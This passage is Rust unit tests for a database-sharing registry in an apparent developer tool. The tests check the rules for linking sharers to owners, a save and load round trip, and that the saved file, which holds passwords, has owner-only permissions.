            engine: "mysql".into(),
            port: Some(3306),
            database: "shop".into(),
            prev: SHARE_KEYS.iter().map(|k| (k.to_string(), None)).collect(),
            since: "t".into(),
        }
    }

    #[test]
    fn share_rules() {
        let mut s = Shares::default();
        assert!(s.add(link("a", "a")).is_err());
        s.add(link("b", "a")).unwrap();
        s.add(link("c", "a")).unwrap();
        assert!(s.add(link("b", "x")).is_err(), "already shares");
        assert!(s.add(link("d", "b")).is_err(), "owner is itself a sharer");
        assert!(s.add(link("a", "z")).is_err(), "sharer owns others");
        assert_eq!(s.sharers_of("a").len(), 2);
        assert_eq!(s.remove("b").unwrap().owner, "a");
        assert!(s.remove("b").is_none());
        let lines = share_lines(&s, &|o| o == "a");
        assert!(lines[0].contains("c uses shop (owner a"));
        assert!(lines[1].contains("warning"));
        assert_eq!(share_lines(&s, &|_| false).len(), 1);
    }

    #[test]
    fn shares_round_trip_privately() {
        let dir = std::env::temp_dir().join(format!("paddock-dbshare-{}", std::process::id()));
        let home = dir.to_string_lossy().into_owned();
        assert!(Shares::load(Some(&home)).links.is_empty());
        let mut s = Shares::default();
        s.add(link("b", "a")).unwrap();
        s.save(Some(&home)).unwrap();
        assert_eq!(Shares::load(Some(&home)), s);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(Shares::path(Some(&home)).unwrap())
                .unwrap()
                .permissions()
                .mode();
            assert_eq!(mode & 0o077, 0, "holds passwords: owner-only");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}
